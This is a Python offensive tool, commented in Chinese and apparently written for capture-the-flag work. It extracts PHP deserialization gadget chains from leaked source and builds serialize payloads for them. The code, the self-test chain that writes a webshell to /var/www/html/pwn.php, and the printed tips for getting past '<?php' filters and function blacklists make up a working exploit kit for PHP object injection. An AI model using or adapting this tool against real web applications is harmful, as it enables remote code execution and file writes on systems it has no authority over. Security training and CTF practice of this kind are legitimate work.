#!/usr/bin/env python3
"""phpgadget —— PHP 反序列化 gadget 提取器 + serialize 构造器(实战教训工具化)。

定位:拿到 PHP 源码泄露页(sdk.php/showsource/备份文件)且有上传/注入点能
落地 serialize 字符串时,两件事最耗时:①通读全部类找魔术方法链;②手写
`O:len:"Cls":n:{...}` 格式(实测坑:长度按字节算、bash heredoc 里 `\\$f` 会
原样进 payload、NULL 要写 N;)。本工具把两件事各一条命令化。

extract:从源码/HTML 提取 class(花括号配平,容忍高亮 HTML),输出
  - 类表:属性(含默认值)/方法(魔术方法标 ★)
  - 调用边:`$this->prop->method(` (类 → prop → 目标方法)
  - 候选链:含 __destruct/__wakeup/__toString 的类出发,沿边到 sink 方法
    (file_put_contents/system/eval/include/mail/unlink/…)
  - 尾部绕过提示:审计拦 `<?php`/`<?=` 时裸 `<?` 常放行;函数黑名单用
    `"file_"."get_contents"` 字符串拼接绕(见 quirks.md)

build:JSON spec → PHP serialize 字符串。spec 语法:
  {"s": "字符串"} | {"i": 42} | "N"(=NULL,直接写字母 N) |
  {"b": true} | {"O": {"class": "Cls", "props": {"k": <spec>, ...}}}
  属性名默认按字符串键出(公开属性);protected 加 \\0*\\0 前缀用
  {"O":{"class":"C","protected":["prop1"]}} 标记。

用法:
  python3 phpgadget.py extract leaked_sdk.html
  curl -s http://h/sdk.php | python3 phpgadget.py extract -
  python3 phpgadget.py build --spec '{"O":{"class":"A","props":{"x":{"s":"1"},"b":{"O":{...}}}}}'
  python3 phpgadget.py build --spec-file chain.json [--b64]   # b64 输出,防 shell 引号地狱
"""
import argparse
import base64
import json
import re
import sys

MAGIC = {"__construct", "__destruct", "__wakeup", "__sleep", "__toString",
         "__call", "__get", "__set", "__invoke", "__unserialize"}
SINKS = {"file_put_contents", "file_get_contents", "system", "exec", "shell_exec",
         "passthru", "popen", "proc_open", "eval", "assert", "include", "require",
         "include_once", "require_once", "unlink", "copy", "rename", "fwrite",
         "fputs", "file", "fopen", "mail", "move_uploaded_file", "putenv",
         "preg_replace", "create_function", "call_user_func", "array_map"}


def strip_html(text: str) -> str:
    """高亮/HTML 包裹的源码 → 纯文本(保 <pre> 内容)。"""
    if text.count("<") < 10 or not re.search(r"<(?:html|span|pre|code)\b", text, re.I):
        return text
    text = re.sub(r"<br\s*/?>", "\n", text, flags=re.I)
    text = re.sub(r"<[^>]+>", "", text)
    import html as _h
    return _h.unescape(text)


def find_classes(src: str) -> list[dict]:
    classes = []
    for m in re.finditer(
            r"\b(?:abstract\s+|final\s+)?class\s+(\w+)(?:\s+extends\s+(\w+))?"
            r"(?:\s+implements\s+[\w\s,]+)?\s*\{", src):
        name, parent = m.group(1), m.group(2)
        i = m.end()
        depth, instr, incomment = 1, "", False
        while i < len(src) and depth:
            c = src[i]
            if incomment:
                if src.startswith("*/", i):
                    incomment, i = False, i + 2
                    continue
                i += 1
                continue
            if instr:
                if c == "\\":
                    i += 2
                    continue
                if c == instr:
                    instr = ""
                i += 1
                continue
            if src.startswith("//", i) or src.startswith("#", i):
                j = src.find("\n", i)
                i = j if j != -1 else len(src)
                continue
            if src.startswith("/*", i):
                incomment = True
                i += 2
                continue
            if c in "'\"":
                instr = c
            elif c == "{":
                depth += 1
            elif c == "}":
                depth -= 1
            i += 1
        body = src[m.end():i - 1] if depth == 0 else src[m.end():i]
        classes.append({"name": name, "parent": parent, "body": body})
    return classes


def parse_class(cls: dict) -> dict:
    body = cls["body"]
    # 属性区 = 第一个 function 之前
    head = body.split("function")[0]
    props = []
    for pm in re.finditer(
            r"(?:public|protected|private|var|static)?\s*\$(\w+)\s*"
            r"(?::\s*[\w|\\?]+)?\s*(?:=\s*([^;]+))?;", head):
        pname, pdefault = pm.group(1), (pm.group(2) or "").strip()
        props.append((pname, pdefault))
    methods = []
    for fm in re.finditer(r"function\s+(\w+)\s*\(", body):
        methods.append(fm.group(1))
    # 调用边:$this->prop->method(
    edges = []
    for em in re.finditer(r"\$this->(\w+)->(\w+)\s*\(", body):
        edges.append((em.group(1), em.group(2)))
    # 方法体粗提取(按方法名切)
    bodies = {}
    for fm in re.finditer(r"function\s+(\w+)\s*\([^)]*\)\s*\{", body):
        j, depth = fm.end(), 1
        while j < len(body) and depth:
            if body[j] == "{":
                depth += 1
            elif body[j] == "}":
                depth -= 1
            j += 1
        bodies[fm.group(1)] = body[fm.end():j - 1]
    return {"name": cls["name"], "parent": cls["parent"], "props": props,
            "methods": methods, "edges": edges, "bodies": bodies}


def candidate_chains(parsed: list[dict]) -> list[str]:
    byname = {c["name"]: c for c in parsed}
    entry = [c for c in parsed if set(c["methods"]) & {"__destruct", "__wakeup", "__toString", "__invoke"}]
    chains = []
    def walk(cls: dict, path: list[str]):
        for prop, callee in cls["edges"]:
            tgt = [c for c in parsed if callee in c["methods"]]
            label = f"{cls['name']}.{'/'.join(m for m in cls['methods'] if m in MAGIC) or '?'}"
            step = f"{path[-1] if path else cls['name']} --{prop}--> {callee}"
            for t in tgt:
                np = path + [f"{cls['name']}.{prop} -> {t['name']}::{callee}"]
                if callee.lower().rstrip("_") in SINKS or callee in SINKS:
                    chains.append(" => ".join(np) + f"  [SINK? {callee}]")
                else:
                    walk(t, np)
            if not tgt and (callee.lower() in SINKS):
                chains.append(" => ".join(path + [f"{cls['name']}.{prop} -> {callee}"]) + "  [SINK]")
    for e in entry:
        walk(e, [])
    # 也扫方法体内的直接 sink 调用
    for c in parsed:
        for mn, mb in c["bodies"].items():
            for s in SINKS:
                if re.search(rf"\b{s}\s*\(", mb):
                    chains.append(f"{c['name']}::{mn} 直接调 {s}()")
    return chains[:40]


# ---------------- serialize 构造 ----------------

def _s_bytes(v: str) -> bytes:
    return v.encode("utf-8")


def php_serialize(spec) -> bytes:
    if spec is None or spec == "N":
        return b"N;"
    if isinstance(spec, bool):
        return b"b:" + (b"1" if spec else b"0") + b";"
    if isinstance(spec, (int, float)):
        return b"i:" + str(int(spec)).encode() + b";"
    if isinstance(spec, str):
        b = _s_bytes(spec)
        return b"s:" + str(len(b)).encode() + b':"' + b + b'";'
    if isinstance(spec, list):
        out = b"a:" + str(len(spec)).encode() + b":{"
        for i, v in enumerate(spec):
            out += php_serialize(i) + php_serialize(v)
        return out + b"}"
    if isinstance(spec, dict):
        # 单键 {s|i|b|O: ...} = 类型包装;多键/其它键 = PHP 数组
        ks = set(spec.keys())
        if ks == {"s"}:
            return php_serialize(spec["s"])
        if ks == {"i"}:
            return b"i:" + str(int(spec["i"])).encode() + b";"
        if ks == {"b"}:
            return b"b:" + (b"1" if spec["b"] else b"0") + b";"
        if "O" in spec and isinstance(spec["O"], dict):
            o = spec["O"]
            cls = o["class"]
            props = o.get("props", {})
            prot = set(o.get("protected", []))
            cb = _s_bytes(cls)
            out = b"O:" + str(len(cb)).encode() + b':"' + cb + b'":' + \
                  str(len(props)).encode() + b":{"
            for k, v in props.items():
                kb = _s_bytes(k)
                if k in prot:  # protected: \0*\0 前缀
                    kb = b"\x00*\x00" + kb
                elif o.get("private", False) and k in o.get("private", []):
                    kb = b"\x00" + cb + b"\x00" + kb
                out += b"s:" + str(len(kb)).encode() + b':"' + kb + b'";' + php_serialize(v)
            return out + b"}"
        out = b"a:" + str(len(spec)).encode() + b":{"
        for k, v in spec.items():
            out += php_serialize(k) + php_serialize(v)
        return out + b"}"
    raise ValueError(f"不支持的 spec 节点: {spec!r}")


SAMPLE = """<?php
class TemplateMetadata { public $name; public $renderer; }
class ReportRenderer {
    public $postProcessor;
    public function warmUp($name) { $this->postProcessor->handle("<!-- cached: " . $name . " -->"); }
}
class ExportPostProcessor {
    public $archiver; public $nextProcessor;
    public function handle($output) { $this->archiver->archive($output); $this->nextProcessor->handle($output); }
}
class LocalFileArchiver {
    public $storagePath; public $compressor;
    public function archive($output) { $this->compressor->compress($output); file_put_contents($this->storagePath, $output); }
}
class EmailNotifier { public $mailer; public function handle($o){ $this->mailer->send($o); } }
"""


def selftest() -> int:
    parsed = [parse_class(c) for c in find_classes(SAMPLE)]
    names = {c["name"] for c in parsed}
    assert {"TemplateMetadata", "ReportRenderer", "ExportPostProcessor",
            "LocalFileArchiver"} <= names, names
    rr = next(c for c in parsed if c["name"] == "ReportRenderer")
    assert ("postProcessor", "handle") in rr["edges"], rr["edges"]
    lfa = next(c for c in parsed if c["name"] == "LocalFileArchiver")
    assert any("file_put_contents" in b for b in lfa["bodies"].values())
    chains = candidate_chains(parsed)
    assert any("file_put_contents" in c for c in chains), chains[:5]
    # serialize:嵌套对象 + NULL + 整数
    spec = {"O": {"class": "TemplateMetadata", "props": {
        "name": {"s": "<? echo 1;"},
        "renderer": {"O": {"class": "ReportRenderer", "props": {
            "postProcessor": {"O": {"class": "ExportPostProcessor", "props": {
                "archiver": {"O": {"class": "LocalFileArchiver", "props": {
                    "storagePath": {"s": "/var/www/html/pwn.php"},
                    "compressor": "N"}}},
                "nextProcessor": "N"}}}}}}}}}
    out = php_serialize(spec)
    expect = (b'O:16:"TemplateMetadata":2:{s:4:"name";s:10:"<? echo 1;";'
              b's:8:"renderer";O:14:"ReportRenderer":1:{s:13:"postProcessor";'
              b'O:19:"ExportPostProcessor":2:{s:8:"archiver";O:17:"LocalFileArchiver":2:{'
              b's:11:"storagePath";s:21:"/var/www/html/pwn.php";s:10:"compressor";N;}'
              b's:13:"nextProcessor";N;}}}')
    assert out == expect, out
    # protected 前缀
    out2 = php_serialize({"O": {"class": "C", "protected": ["x"], "props": {"x": {"i": 1}}}})
    assert out2 == b'O:1:"C":1:{s:4:"\x00*\x00x";i:1;}', out2
    print("phpgadget selftest: PASS(类提取/调用边/sink 链/serialize 嵌套+NULL+protected)")
    return 0


def main() -> int:
    ap = argparse.ArgumentParser(description="PHP gadget 提取 + serialize 构造")
    sub = ap.add_subparsers(dest="cmd", required=True)
    p = sub.add_parser("extract", help="从源码/HTML 提取类与 gadget 链")
    p.add_argument("file", help="文件路径或 - (stdin)")
    p.add_argument("--chains-only", action="store_true")
    p2 = sub.add_parser("build", help="JSON spec → PHP serialize 字符串")
    p2.add_argument("--spec", default="")
    p2.add_argument("--spec-file", default="")
    p2.add_argument("--b64", action="store_true", help="同时输出 base64(shell 中转)")
    if "--selftest" in sys.argv:
        return selftest()
    a = ap.parse_args()
    if a.cmd == "extract":
        text = sys.stdin.read() if a.file == "-" else open(a.file, encoding="utf-8", errors="ignore").read()
        src = strip_html(text)
        parsed = [parse_class(c) for c in find_classes(src)]
        print(f"== 提取到 {len(parsed)} 个类")
        for c in parsed:
            magic = [m for m in c["methods"] if m in MAGIC]
            print(f"\n[class] {c['name']}" + (f" extends {c['parent']}" if c["parent"] else ""))
            for pn, pd in c["props"]:
                print("    $" + pn + (f" = {pd}" if pd else ""))
            for mn in c["methods"]:
                print(f"    func {mn}()" + ("   ★MAGIC" if mn in MAGIC else ""))
            for prop, callee in c["edges"]:
                print(f"    edge: $this->{prop} -> {callee}()")
        if not a.chains_only:
            print("\n== 候选链(入口=魔术方法,出口=sink):")
            for ch in candidate_chains(parsed) or ["(未发现,看类表手工组合)"]:
                print("  " + ch)
            print("\n== 审计绕过提示(quirks.md):")
            print("  - `<?php`/`<?=` 被拦时试裸 `<?`;函数黑名单用字符串拼接 "
                  '`$f="file_"."get_contents";$f("/flag");`')
            print("  - serialize 落地用 build --b64 输出再 base64 -d,防 heredoc/引号吃 $ 和引号")
        if not parsed:
            print("(未提取到 class:确认是 PHP 源码泄露页,或 --selftest 看支持的格式)")
            return 1
        return 0
    if a.cmd == "build":
        raw = a.spec if a.spec else (open(a.spec_file, encoding="utf-8").read()
                                     if a.spec_file else "")
        if not raw:
            print("phpgadget build: 需要 --spec 或 --spec-file", file=sys.stderr)
            return 1
        out = php_serialize(json.loads(raw))
        print(out.decode("utf-8", "replace"))
        if a.b64:
            print("B64:", base64.b64encode(out).decode())
        return 0
    return 1


if __name__ == "__main__":
    sys.exit(main())
